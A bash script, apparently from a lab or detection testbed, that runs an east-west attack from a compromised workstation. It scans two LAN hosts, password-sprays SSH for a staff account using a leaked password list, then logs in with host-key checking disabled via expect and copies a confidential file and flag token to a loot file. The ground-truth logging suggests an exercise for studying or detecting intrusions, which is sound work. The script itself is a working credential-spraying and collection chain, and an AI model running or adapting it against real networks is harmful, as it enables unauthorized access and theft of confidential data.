#!/bin/bash
# Reproducible east-west (user-to-user) scenario, launched from the compromised
# workstation ws1 against the office LAN.
#   1. discover hosts/services on the local LAN
#   2. crack the staff account on ws2 by spraying the leaked password list
#   3. log into ws2 and read its confidential file
# Usage: attack.sh [fast|slow]      (scan rate; default fast)
RATE=${1:-fast}
WS2=10.1.1.12
ADMIN=10.1.1.13
USER=staff
LOOT=$HOME/loot.txt
TRUTH=$HOME/attack_truth.log

note(){ echo "$(date +%s) A $1 10.1.1.11 $2" >>"$TRUTH"; }

echo "=== [1] discovery (rate=$RATE) ==="
note scan "$WS2,$ADMIN"
~/.local/bin/scan.py --rate "$RATE" $WS2 $ADMIN

echo "=== [2] credential access (password spray on $USER@$WS2) ==="
note spray "$WS2"
PW=$(~/.local/bin/sshspray.sh $USER $WS2 ~/passwords.txt | awk '/^FOUND/{print $NF}')
if [ -z "$PW" ]; then echo "spray failed - no password recovered (host may be isolated)"; exit 1; fi
echo "recovered password: $PW"

echo "=== [3] collection: read the confidential file from ws2 ==="
note collect "$WS2"
rm -f "$LOOT"
EXP=$(mktemp)
cat > "$EXP" <<EXPECT
log_file -a $LOOT
set timeout 12
spawn ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null $USER@$WS2 cat secret.txt
expect {
    -re {[Pp]assword:} { send "$PW\r"; exp_continue }
    eof
}
EXPECT
expect -f "$EXP"; rm -f "$EXP"

TOKEN=$(grep -oE 'WSFLAG=[0-9a-fA-F]+' "$LOOT" | head -1 | cut -d= -f2)
echo
if [ -n "$TOKEN" ]; then
    echo "=== done; ws2's secret file staged at $LOOT on ws1 ==="
    echo "RESULT ws_token=$TOKEN"
else
    echo "collection failed - no token recovered (host may be isolated)"
    exit 1
fi
